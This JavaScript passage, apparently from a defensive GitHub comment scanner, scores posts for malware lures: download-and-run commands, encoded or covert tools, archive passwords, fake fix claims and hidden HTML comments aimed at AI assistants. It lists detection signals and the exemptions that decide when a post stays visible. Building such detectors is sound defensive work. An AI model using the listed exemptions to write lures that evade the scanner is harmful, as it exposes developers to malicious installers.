const OUTSIDER_PATH = new RegExp(`/refs/pull/|/pull/\\d+/|/[0-9a-f]{7,40}${COMMIT}|-g[0-9a-f]{4,40}${COMMIT}|^/[^/]+/[^/]+/files/`);
// where only a branch, a tag or a commit can stand, four characters of a commit are enough for GitHub
const SHORT_COMMIT = new RegExp(`^/[^/]+/[^/]+/(?:(?:raw|archive|zipball|tarball|blob)/)?[0-9a-f]{4,6}${COMMIT}`);
/** GitHub reads refs%2Fpull like refs/pull. */
function byOutsider(path) {
  let plain;
  try { plain = decodeURIComponent(path).toLowerCase().replace(/\/{2,}/g, '/'); } catch { return true; }
  return OUTSIDER_PATH.test(plain) || SHORT_COMMIT.test(plain);
}

// what an explanation of an attack calls the other side. No other name may match, because anybody can buy evil-fix.com
const MADE_UP = /^(?:www\.)?(?:attacker|evil)\.com$/;

/** Addresses by their host, so that a link is held against a few of them and not against all. */
const byHost = (list) => {
  const hosts = new Map();
  for (const x of list) {
    const entry = x.toLowerCase().replace(/^https?:\/\//, '');
    const host = entry.split('/', 1)[0];
    hosts.set(host, [...(hosts.get(host) ?? []), entry]);
  }
  return hosts;
};
const KNOWN_HOSTS = byHost(INSTALLERS);

export function trustCheck({ repo, allow = [], learned = [] }) {
  const known = [KNOWN_HOSTS, byHost(allow)];
  const exact = new Set(learned);
  const matches = (entry, full) => {
    if (!entry.includes('/')) return true;
    if (entry.endsWith('*')) return full.startsWith(entry.slice(0, -1));
    return full === entry || (full.startsWith(entry) && (entry.endsWith('/') || /^[/.]/.test(full.slice(entry.length))));
  };
  return (u) => {
    if (u.username || u.password) return false;
    if (MADE_UP.test(u.hostname)) return true;
    const path = u.pathname.toLowerCase();
    const onGitHub = u.hostname === 'github.com' || u.hostname === 'raw.githubusercontent.com';
    if (onGitHub && byOutsider(path)) return false;
    if (onGitHub && repo && path.startsWith(`/${repo}/`)) return true;
    const full = u.hostname + path;
    return exact.has(full.replace(/\/$/, '')) || known.some((hosts) => hosts.get(u.hostname)?.some((e) => matches(e, full)));
  };
}

/**
 * Install addresses found in a README. Full addresses only: a docs pull request
 * could slip one in, and that should not unlock a whole site.
 */
export function installAddresses(readme) {
  const found = new Set();
  const segs = segments(plainSigns(clean(String(readme ?? '').slice(0, MAX_INPUT))));
  const stepped = new Set(steppedDownloads(segs).map((x) => x.command));
  for (const seg of [...segs, ...stepped]) {
    const ids = commandSignals(seg, () => false);
    if (!stepped.has(seg) && !ids.has('ps-download-run') && !ids.has('shell-download-run')) continue;
    if (['hidden-address', 'encoded-command', 'system-tool-remote', 'covert-tool'].some((id) => ids.has(id))) continue;
    const bare = [...seg.matchAll(BARE_HOST)].map((m) => `https://${m[1]}`).join(' ');
    for (const u of parseUrls(`${seg} ${bare}`)) {
      const path = u.pathname.toLowerCase();
      if (u.username || u.password || inList(u.hostname, FILE_HOSTS) || inList(u.hostname, SHORTENERS)) continue;
      if (/^[\d.]+$/.test(u.hostname) || byOutsider(path)) continue;
      found.add((u.hostname + path).replace(/\/$/, ''));
    }
  }
  return [...found].slice(0, 50);
}

/** The text as the page shows it, with every link written out. */
const readable = (shown) => plainLinks(settleFences(decoded(clean(shown))));

/**
 * Score one post.
 * @param {string} body Markdown source of the post.
 * @param {{repo?: string, allow?: string[], accountAgeDays?: number|null, replySeconds?: number|null,
 *          previousBody?: string|null, editDelaySeconds?: number|null, repeated?: boolean,
 *          title?: string, ref?: string, isOpening?: boolean, isRelease?: boolean, isThreadAuthor?: boolean, learned?: string[]}} [ctx]
 * @returns {{score: number, signals: {id: string, points: number, text: string}[], hold: string|null, bare?: boolean}}
 *          `hold` says why a post must stay visible whatever its score.
 */
export function analyze(body, ctx = {}) {
  const raw = String(body ?? '').slice(0, MAX_INPUT);
  // HTML comments are invisible on the page, but AI assistants do read them
  const { shown, comments } = splitComments(raw, true);
  const { text: spaced, disguised } = readable(openAlerts(shown));
  // the page shows one space where the source has many, and only what looks for a command out of view needs all of them
  const text = narrow(spaced);
  const title = narrow(ctx.title ?? '');
  const repo = (ctx.repo ?? '').toLowerCase();
  const isSafe = trustCheck({ ...ctx, repo });

  const hits = new Set();
  // the ways to read a text have most of their lines in common
  const judged = new Map();
  const judge = (seg) => {
    if (!judged.has(seg)) judged.set(seg, [...commandSignals(seg, isSafe)]);
    return judged.get(seg);
  };
  const look = (t) => {
    const written = segments(plainSigns(t));
    const ways = [written, ...[asCmd, asShell].map((as) => written.map(as)).filter((segs) => segs.some((seg, n) => seg !== written[n]))];
    const ids = ways.flatMap((segs) => segs.flatMap(judge));
    return ids.some((id) => DANGER.has(id)) ? ids : [...ids, ...ways.flatMap((segs) => [...steppedSignals(segs, isSafe)])];
  };
  // the reader copies what the page shows, so i<b></b>rm is irm
  const scan = (t) => {
    const page = plainLinks(withoutMarks(withoutTags(t))).text;
    return page === t ? look(t) : [...new Set([...look(t), ...look(page)])];
  };
  for (const id of scan(spaced)) hits.add(id);
  const strange = (t) => parseUrls(t).filter((u) => !isSafe(u) && !privateIp(u.hostname) && u.hostname !== 'localhost');
  const lookAtLinks = (t, urls) => linkSignals(t, urls, repo, isSafe, ctx.isOpening, ctx.accountAgeDays, title);
  for (const id of lookAtLinks(text, strange(text))) hits.add(id);
  // and the same words once more without their bold print
  const plain = withoutStyle(withoutTitles(text));
  if (plain !== text) for (const id of lookAtLinks(plain, strange(plain))) if (id !== 'mass-mention') hits.add(id);
  if (disguised) hits.add('disguised-link');
  const named = inOneForm(text);
  if (named !== text) for (const way of new Set([named, withoutStyle(withoutTitles(named))])) for (const id of lookAtLinks(way, strange(way))) if (id !== 'mass-mention') hits.add(id);
  for (const id of agentSignals(raw, text, comments, title, isSafe)) hits.add(id);
  if (plain !== text) for (const id of agentSignals('', plain, [], '', isSafe)) hits.add(id);
  const words = foldLookalikes(text);
  if (([...hits].some((id) => DANGER.has(id)) || BROWSER_PASTE.test(text)) && asksToPaste(words)) hits.add('paste-and-run');

  // asks for a review only, so it never helps to hide a post
  if (ctx.isThreadAuthor || ctx.isRelease || [...hits].some((id) => DANGER.has(id))) for (const id of ['patched-build', 'fix-archive', 'odd-archive']) hits.delete(id);
  const prose = withoutFences(text).replace(/`[^`\n]{0,2000}`/g, ' ');
  // tools keep notes in HTML comments, and those are full of quotes and semicolons
  const inComment = (c) => [SUBSTITUTED, BODY_CODE, BODY_PIPE, PACKED_ENV].some((re) => re.test(c));
  if (TITLE_CODE.test(title) || TITLE_BREAK.test(title) || SUBSTITUTED.test(title) || REF_CODE.test(ctx.ref ?? '')
    || BODY_CODE.test(prose) || BODY_PIPE.test(prose) || PACKED_ENV.test(prose) || comments.some((c) => inComment(narrow(clean(c))))) hits.add('workflow-code');
  const isContent = (id) => RULE[id].kind === 'content';
  if (![...hits].some(isContent)) return { score: 0, signals: [], hold: null };

  if (asksToRun(words)) hits.add('run-request');
  if (claimsFix(words) || sameHere(words)) hits.add('fix-claim');
  // npm and other tools print "critical security vulnerability" into every log
  if ([prose, withoutStyle(prose)].some((t) => URGENT.test(t) || says('alert', t))) hits.add('urgent-alert');
  // a new account is only interesting when the post is trying to sell something
  if (ctx.previousBody != null && (ctx.editDelaySeconds ?? 0) >= 3600
    && !scan(readable(openAlerts(splitComments(String(ctx.previousBody).slice(0, MAX_INPUT), true).shown)).text).some((id) => DANGER.has(id))) hits.add('edited-in');
  // developers post install commands all day long, somebody new handing one over deserves a look
  const bare = !hits.has('workflow-code') && [...hits].some((id) => DANGER.has(id)) && ![...hits].some((id) => LURE.has(id) || DISGUISE.has(id));
  const visitor = !ctx.isOpening && !ctx.isThreadAuthor && !ctx.isRelease;
  const authorCounts = bare ? visitor : [...hits].some((id) => LURE.has(id) || id === 'hidden-address');
  if (authorCounts && typeof ctx.accountAgeDays === 'number') {
    if (ctx.accountAgeDays < 7) hits.add('account-days-old');
    else if (ctx.accountAgeDays < 60) hits.add('account-new');
  }
  if (authorCounts && typeof ctx.replySeconds === 'number' && ctx.replySeconds >= 0 && ctx.replySeconds <= 120) hits.add('instant-reply');
  if (ctx.repeated) hits.add('repeated-text');
  // Known installers and the ones in the README do not get this far. It needs no words, so it works in every language.
  if (bare && visitor && typeof ctx.accountAgeDays === 'number' && hits.has('ps-download-run')
    && [text, plain].some((t) => {
      const joined = onLines(withoutQuotes(t));
      return [...joined.matchAll(RUNS_AT_ONCE)].some((m) => {
        // the address of the command, and not one that the sentence around it mentions
        const inside = parseUrls(m[0]);
        const urls = inside.length ? inside : parseUrls(joined.slice(m.index, m.index + 4000).split('\n')[0]).slice(0, 1);
        return !urls.length || urls.some((u) => !isSafe(u));
      });
    })) hits.add('unknown-script');

  const signals = [...hits].map((id) => ({ id, points: RULE[id].points, text: RULE[id].text })).sort((a, b) => b.points - a.points);
  const has = (set) => [...hits].some((id) => set.has(id));
  // `bare` tells the caller that the author would make a difference
  if (bare && !hits.has('account-days-old') && !hits.has('account-new') && !hits.has('unknown-script')) return { score: 0, signals: [], hold: null, bare: visitor };
  const hold = reasonToHold();
  if (bare && hold !== 'evidence') return { score: 0, signals: [], hold: null };
  return { score: Math.min(100, signals.reduce((n, x) => n + x.points, 0)), signals, hold };

  function reasonToHold() {
    if (ctx.isThreadAuthor) return 'own-thread';
    // a long text with a link and a password in it can be somebody's log
    if (hits.has('archive-password') && inSight(prose).length >= 3000) return 'evidence';
    const danger = [...hits].filter((id) => DANGER.has(id));
    const inOwnWords = (t) => withoutFences(withoutQuotes(t)).replace(/`[^`\n]{0,2000}`/g, ' ');
    const unquoted = withoutQuotes(text), own = inOwnWords(text);
    const dangerIn = (t) => {
      const left = new Set([...scan(t), ...[...new Set([t, inOneForm(t)].flatMap((x) => [x, withoutStyle(x)]))].flatMap((x) => [...lookAtLinks(x, parseUrls(x))])]);
      return danger.some((id) => left.has(id));
    };
    // a warning that is folded away has warned nobody, unless the command is folded away with it
    const sight = withoutUnseen(text), unfolded = withoutFolded(sight);
    const visible = unfolded === sight || !dangerIn(unfolded) ? sight : unfolded;
    const shown = inOwnWords(visible);
    if (warns(visible) && (!sellsIt(own) || warnsOfThis(shown))) return 'warning';
    const said = shown.replace(/["“”„«»][^"“”„«»\n]{0,300}["“”„«»]/g, ' ');
    if (doubts(shown) && !SELF_SOLD.test(said)) return 'question';
    if (danger.length && unquoted !== text && !dangerIn(unquoted)) {
      // a real quote brings the sales talk along, a lure only dresses its command up as one
      const quoted = [...text.matchAll(QUOTE_LINES)].filter((m) => !m[1]).map((m) => m[0]).join('\n').replace(/^[ \t]{0,3}>[ \t]?/gm, '');
      if (!(claimsFix(own) && asksToRun(own)) || claimsFix(quoted) || asksToRun(quoted)) return 'quote';
    }
    // only what follows the mail header is quoted, and a reply has its own words above it
    const mail = MAIL_REPLY.exec(text);
    if (mail && MAIL_REPLY.test(visible) && /\p{L}{2}/u.test(text.slice(0, mail.index)) && !dangerIn(text.slice(0, mail.index))) return 'quote';
    // Somebody who opens an issue with nothing but the command is more likely to complain about it than to sell it.
    if (!danger.length || !has(PROOF) || !(has(LURE) || (isCovert(hits) && !ctx.isOpening))) return 'evidence';
    // A new account alone proves little. "Same error, I installed it like this" is what newcomers write.
    const aboutText = [...hits].some((id) => PROOF.has(id) && id !== 'account-days-old' && id !== 'instant-reply');
    const sold = claimsFix(text) || [...hits].some((id) => LURE.has(id) && id !== 'fix-claim' && id !== 'run-request');
    return aboutText || sold ? null : 'evidence';
  }
}

// A post is hidden only with something from DANGER, LURE and PROOF, whatever its
// score. This is what keeps ordinary comments safe: in 0.2.0 points alone could
// hide a post, and on real comments 34 of 35 hits were wrong.
// Covert commands can do without a lure, since nobody writes one by accident.
const DANGER = new Set(['ps-download-run', 'shell-download-run', 'system-tool-remote', 'covert-tool', 'encoded-command', 'password-prompt', 'archive-password']);
const LURE = new Set(['paste-and-run', 'run-request', 'fix-claim', 'fake-check', 'urgent-alert', 'archive-password', 'edited-in']);
const DISGUISE = new Set(['hidden-address', 'encoded-command', 'covert-tool', 'password-prompt', 'hidden-instructions', 'off-screen']);
const PROOF = new Set([...DISGUISE, 'archive-password', 'fake-check', 'stealth-flags', 'quarantine-off',
  'account-days-old', 'instant-reply', 'edited-in']);
const isCovert = (hits) => hits.has('covert-tool') || (hits.has('hidden-address') && hits.has('ps-download-run'));

export function verdict({ score, hold = null }, { warnAt = 40, hideAt = 60 } = {}) {
  if (score >= hideAt && !hold) return 'malicious';
  return score >= warnAt ? 'suspicious' : 'clean';
}
